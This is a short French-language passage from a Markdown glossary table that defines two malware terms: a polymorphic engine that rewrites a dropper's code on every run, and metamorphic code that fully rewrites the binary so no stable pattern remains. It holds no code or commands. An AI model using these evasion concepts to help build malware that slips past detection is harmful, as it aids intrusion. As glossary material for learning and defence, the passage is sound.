| **Polymorphic Engine** | Moteur qui réécrit le code du dropper à chaque exécution tout en gardant la même fonction |
| **Metamorphic** | Variante encore plus avancée : réécriture complète du binaire, aucun pattern stable |
```